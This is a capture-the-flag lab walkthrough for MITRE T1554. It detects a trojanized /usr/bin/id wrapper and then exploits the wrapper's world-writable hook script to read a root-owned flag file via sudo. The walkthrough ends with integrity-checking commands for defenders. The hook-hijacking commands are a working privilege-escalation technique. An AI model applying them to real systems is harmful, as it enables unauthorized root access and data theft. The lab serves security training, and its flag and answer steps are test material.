# T1554 – Compromise Client Software Binary | Solution Walkthrough
**Difficulty:** Hard | **OS:** Linux | **MITRE:** T1554

## Objective
Detect a trojanized system binary (`/usr/bin/id` replaced with a wrapper), find
the hidden payload hook, and exploit it to retrieve the flag.

## Step 1 – Detect Modified Binary
```bash
# Compare file sizes:
ls -la /usr/bin/id /usr/bin/id.real
# id is larger than expected — a compiled C wrapper is bigger than the real id

# Check with strings:
strings /usr/bin/id | grep -E 'binary_hook|id.real|system|execv'
# → /opt/.binary_hook   id.real   (reveals the trojan's internals!)

# Hash comparison:
sha256sum /usr/bin/id /usr/bin/id.real
# Different hashes confirm replacement

# Check file type:
file /usr/bin/id
# ELF 64-bit LSB executable (custom compiled — not the package binary)
```

## Step 2 – Find the Hook
```bash
ls -la /opt/.binary_hook
# -rwxrwxrwx  ← world-writable!
cat /opt/.binary_hook
```

## Step 3 – Hijack Hook
```bash
cat > /opt/.binary_hook << 'EOF'
#!/bin/bash
sudo cat /root/.flags/flag.txt > /tmp/flag.txt && chmod 644 /tmp/flag.txt
EOF
chmod +x /opt/.binary_hook
```

## Step 4 – Trigger via the Trojanized Binary
```bash
/usr/bin/id
# uid=1001(player) gid=1001(player) groups=...  ← real id output
# Hook fires silently in background
sleep 2
cat /tmp/flag.txt
# HACKTIFY{BINARY_TROJAN_PERSISTENCE_<hash>}
```

## Real-World Detection
```bash
# Verify binary against package database:
dpkg --verify 2>/dev/null | grep 'id$'
# OR with debsums:
debsums coreutils 2>/dev/null | grep -v OK

# AIDE / Tripwire for file integrity monitoring
aide --check 2>/dev/null | grep /usr/bin/id
```
